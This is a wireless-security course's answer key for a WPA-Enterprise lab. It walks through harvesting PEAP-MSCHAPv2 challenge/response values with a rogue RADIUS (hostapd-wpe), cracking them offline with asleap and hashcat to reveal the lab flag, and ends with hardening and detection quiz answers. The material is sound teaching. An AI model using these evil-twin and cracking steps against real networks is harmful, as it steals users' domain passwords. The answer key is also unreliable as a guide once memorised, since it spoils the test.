# Answers: Attacking WPA Enterprise

Course: PEN-210 (Wireless Network Attacks) · Module 11 · Level 200 (OSWP)

Worked solutions to `lab/README.md`. Generate the artifacts first:

```bash
cd ../lab && python3 generate_enterprise_lab.py
```

Commands assume you run them from the `lab/` directory. The generator is deterministic, so your values
will match these exactly.

**Flag (recovered password of `j.reyes`):** `Autumn#2024`

Reference values (from `hostapd-wpe.log`):

```
username  : j.reyes
challenge : 0fc189cc555f76bf                                  (8-byte ChallengeHash)
response  : 165d8aa33584b40a5d3c896ed38a32ecc50a11bc0f9ec099  (24-byte NT-Response)
```

---

## Exercise 1 — Stand up enterprise auth and name the three roles

Start the server and authenticate as a supplicant:

```bash
cd freeradius
docker compose up -d                              # freeradius/freeradius-server:3.2.3
docker cp pen210-radius:/etc/raddb/certs/ca.pem ./ca.pem
eapol_test -c eapol_test_secure.conf -a 127.0.0.1 -s testing123
```

Expected tail:

```
EAP: Status notification: remote certificate verification (param=success)
...
EAP-MSCHAPV2: Derived Master Key
CTRL-EVENT-EAP-SUCCESS ...
SUCCESS
```

In the FreeRADIUS `-X` window you see the outer identity, the TLS tunnel, and the inner MSCHAP check:

```
(0) Received Access-Request ...
(0)   User-Name = "anonymous"
(0) eap_peap: ... TLS established
(0)   ... MSCHAP: Auth-Type MS-CHAP
(0)   ... User-Name = "j.reyes"
(0) Sent Access-Accept ...
```

**Answers:**

- **Supplicant** = `eapol_test` (standing in for the client's 802.1X software). **Authenticator/NAS**
  = the AP/WLC; here the RADIUS client defined in `clients.conf` (the `lab` client, secret
  `testing123`) plays that role. **Authentication server** = FreeRADIUS, which runs the EAP method and
  returns Access-Accept/Reject.
- The **supplicant↔NAS** leg is **EAPOL over 802.11** (802.1X). The **NAS↔server** leg is **RADIUS
  over UDP** (ports 1812/1813), protected by the shared secret. The EAP method runs end-to-end between
  supplicant and RADIUS; the NAS only relays it.
- **Outer identity:** `anonymous`. **EAP method:** **PEAPv0 with inner EAP-MSCHAPv2**.

## Exercise 2 — Prove which client configuration is vulnerable

```bash
eapol_test -c eapol_test_secure.conf   -a 127.0.0.1 -s testing123     # SUCCESS (cert validated)
eapol_test -c eapol_test_insecure.conf -a 127.0.0.1 -s testing123     # SUCCESS (cert ignored)
```

Both succeed against the *real* server, so the difference is not visible here as a pass/fail — it is
visible in **what each client checks**. Diff the two profiles:

```bash
diff eapol_test_secure.conf eapol_test_insecure.conf
```

The secure profile has:

```
ca_cert="./ca.pem"
domain_suffix_match="Example Server Certificate"
```

and the insecure profile has **neither**.

**Answer:** `eapol_test_secure.conf` **validates the server certificate** — it requires the server's
cert to chain to the pinned `ca_cert` *and* the name to match `domain_suffix_match`. If a rogue RADIUS
presents any other certificate, the secure client aborts the TLS handshake **before sending the inner
MSCHAPv2 credential**. `eapol_test_insecure.conf` has no `ca_cert` and no name check, so it builds the
tunnel to **any** server that answers and then sends the MSCHAPv2 response inside it. The insecure
profile is therefore the one a rogue RADIUS can harvest from: it never verifies who it is talking to.

(You can see the real refusal in Exercise 6, or by pointing the secure client at a server with a
different/untrusted cert — it logs `remote certificate verification (param=fail)` and sends no
credential.)

## Exercise 3 — Fingerprint the EAP method from the capture

```bash
tshark -r eap-exchange.pcap -T fields \
  -e frame.number -e eap.code -e eap.id -e eap.type -e eap.identity
```

```
1                       # EAPOL-Start (no EAP packet)
2   1   1   1           # EAP-Request/Identity
3   2   1   1   anonymous   # EAP-Response/Identity  -> outer identity
4   1   2   25          # EAP-Request  type 25  -> PEAP chosen
5   2   2   25          # EAP-Response type 25  -> TLS ClientHello
6   1   3   25
7   2   3   25
8   1   4   25
9   2   4   25
10  3   4               # EAP-Success
```

Confirm the EAPOL framing and that only type 25 appears after identity:

```bash
tshark -r eap-exchange.pcap -T fields -e frame.number -e eapol.type -e eap.type
# frame 1 -> eapol.type 1 (Start); frames 4-9 -> eap.type 25 (PEAP)
```

**Answers:**

- **EAP method:** **PEAP**, EAP **type 25**.
- **Outer identity:** `anonymous` (frame 3).
- The inner MSCHAPv2 username (`j.reyes`), challenge, and NT-response are **not** in this capture
  because they are exchanged **inside the TLS tunnel** that opens at frame 5. A passive sniffer sees
  only ciphertext after that point (frames 6-9 are opaque TLS records). That is exactly why the real
  attack must be an **active rogue-RADIUS** one — the rogue server terminates the tunnel and can read
  the inner exchange — rather than passive sniffing.

## Exercise 4 — Extract the MSCHAPv2 challenge/response

```bash
grep -E 'username|challenge|response|hashcat' hostapd-wpe.log
```

```
    username:        j.reyes
    challenge:       0f:c1:89:cc:55:5f:76:bf
    response:        16:5d:8a:a3:35:84:b4:0a:5d:3c:89:6e:d3:8a:32:ec:c5:0a:11:bc:0f:9e:c0:99
    hashcat NETNTLM: j.reyes::::165d8aa33584b40a5d3c896ed38a32ecc50a11bc0f9ec099:0fc189cc555f76bf
```

Strip the colons for tool input:

```bash
CHAL=0fc189cc555f76bf
RESP=165d8aa33584b40a5d3c896ed38a32ecc50a11bc0f9ec099
```

**asleap** arguments:

```bash
asleap -C $CHAL -R $RESP -W wordlist.txt
```

**hashcat -m 5500** hash line (write to `hash.txt`):

```
j.reyes::::165d8aa33584b40a5d3c896ed38a32ecc50a11bc0f9ec099:0fc189cc555f76bf
```

**Answers:** username `j.reyes`; **challenge** `0fc189cc555f76bf` is the 8-byte MSCHAPv2
**ChallengeHash** = `SHA1(PeerChallenge || AuthenticatorChallenge || Username)[0:8]`; **response**
`165d8aa3...c099` is the 24-byte **NT-Response** = three DES encryptions of the ChallengeHash under the
21-byte-padded NT hash of the password. The hashcat `-m 5500` field order is
`user::::<NT-response>:<challenge>` — response first, challenge last.

## Exercise 5 — Crack the password offline (recover the flag)

```bash
asleap -C 0fc189cc555f76bf \
       -R 165d8aa33584b40a5d3c896ed38a32ecc50a11bc0f9ec099 \
       -W wordlist.txt
```

```
hash bytes:        ...
NT hash:           62699f63e120626d65d1056e3108aebd
password:          Autumn#2024
```

And with hashcat:

```bash
printf 'j.reyes::::165d8aa33584b40a5d3c896ed38a32ecc50a11bc0f9ec099:0fc189cc555f76bf\n' > hash.txt
hashcat -m 5500 hash.txt wordlist.txt --force
hashcat -m 5500 hash.txt --show
# j.reyes::::165d8aa3...c099:0fc189cc555f76bf:Autumn#2024
```

Both tools agree: the recovered NT hash is `62699f63e120626d65d1056e3108aebd` and the plaintext is
**`Autumn#2024`**.

**Flag:** `Autumn#2024`

**Why it cracks (one sentence):** the NT hash is **unsalted MD4(password)**, the **challenge is known**
(it is in the capture), and the response construction reduces to **DES-56**, so each wordlist guess can
be turned into a candidate NT-Response and compared to the captured one — a match is the password.
**On a real corporate network** `Autumn#2024` would typically be the user's **Active Directory domain
password**, usable well beyond Wi-Fi (VPN, mail, RDP), which is why this attack is so damaging.

## Exercise 6 — (OPTIONAL, hardware + isolated-lab only) the live evil twin

Only against your own AP/RADIUS/client in an RF-isolated environment. Reference outline (no turnkey
kit):

```bash
# rogue RADIUS + AP that presents an untrusted cert and logs inner MSCHAPv2
sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf      # SSID set to PEN210-CORP
# connect YOUR OWN test client configured like eapol_test_insecure.conf -> it leaks
# connect YOUR OWN test client configured like eapol_test_secure.conf   -> it refuses
```

**Expected:** the secure client logs a server-certificate verification failure and sends **no**
credential; the insecure client completes inner MSCHAPv2 and `hostapd-wpe` logs
`username / challenge / response` in the same format as `hostapd-wpe.log`. Feeding that live value into
the Exercise 5 commands recovers your own test password, confirming the whole chain. Tear the rogue AP
down immediately afterwards. If you have no hardware, Exercises 1-5 already cover every analytical step;
the generated files are the exact offline substitute.

---

## Self-check quiz

1. Name the three 802.1X roles and say which protocol carries the supplicant↔authenticator leg and
   which carries the authenticator↔server leg.
2. In PEAP/EAP-TTLS, what does the TLS tunnel protect, and what single client-side check must hold for
   that protection to mean anything?
3. Why is attacking WPA-Enterprise *not* about breaking AES or the 4-way handshake?
4. What is the purpose of the `anonymous` **outer** identity, and where does the **real** username
   appear?
5. Give the three properties of MSCHAPv2 that make a captured challenge/response crackable offline.
6. Which hashcat mode cracks an MSCHAPv2 exchange, and what is the field order of the hash line?
7. Why can a *passive* capture of a PEAP exchange **not** yield the password, and what kind of attack
   is required instead?
8. What does EAP-TLS change that makes the rogue-RADIUS credential attack pointless against it?
9. For a network that must keep PEAP-MSCHAPv2, list the client-configuration controls that close the
   vulnerability.
10. Name two ways to **detect** a rogue-RADIUS / evil-twin attack even when some clients are hardened.

### Quiz answers

1. **Supplicant** (client 802.1X software), **authenticator** (the AP/NAS), **authentication server**
   (RADIUS). Supplicant↔authenticator is **EAPOL over 802.11**; authenticator↔server is **RADIUS over
   UDP**. The EAP method runs end-to-end between supplicant and server; the authenticator only relays.
2. It protects the **inner authentication** (for PEAP, the EAP-MSCHAPv2 username and
   challenge/response). It only means anything if the client **validates the server's certificate**
   (correct CA chain *and* expected server name) before sending the inner credential.
3. Because the data-plane crypto (CCMP/AES) and the 4-way handshake are identical to WPA2-Personal and
   are not the weak point. The attack targets the **authentication** step, and the loot is a **user
   credential**, not the Wi-Fi key.
4. The `anonymous` outer identity keeps the **real username off the air** (it is sent only inside the
   TLS tunnel). The real username (`j.reyes`) appears **inside the tunnel** and in a rogue RADIUS's log.
5. (a) The **NT hash is unsalted** `MD4(password)`; (b) the **challenge is known** (captured); (c) the
   **NT-Response reduces to DES-56** (the NT hash is zero-padded to 21 bytes, so the third DES key has
   only 16 bits of entropy). Together these let any guessed password be verified against the capture —
   and the NT hash itself recovered wordlist-free.
6. **Mode 5500** (NetNTLMv1 / MSCHAPv2). Field order: `username::::<NT-response>:<challenge>` — the
   24-byte response first, the 8-byte challenge last (domain and LM fields empty).
7. In PEAP the inner MSCHAPv2 is **inside the TLS tunnel**, so a passive sniffer sees only encrypted
   records after the tunnel opens — it never sees the challenge/response. You need an **active
   rogue-RADIUS / evil-twin** attack, which terminates the tunnel on the attacker's server and reads
   the inner exchange (relying on the victim client failing to validate the cert).
8. **EAP-TLS** authenticates the client with its **own certificate** and sends **no password** at all,
   so there is nothing crackable for a rogue RADIUS to capture. (It is also mutually authenticated.)
9. Pin a specific (ideally private) **CA certificate** to trust; pin the expected **server name**
   (`domain_suffix_match` / `subject_match`, or "connect to these servers" on Windows); and **disable
   the user's ability to approve new servers/CAs** — all pushed centrally via MDM/GPO so there is no
   per-user override.
10. Any two of: a **WIDS/WIPS** flagging a second BSSID advertising your SSID (different OUI/channel/
    signal); a burst of **server-certificate/TLS verification failures** across hardened clients;
    monitoring RADIUS for **Access-Reject storms or auths from unknown NAS IPs**; a honeypot SSID that
    should never see auth attempts.
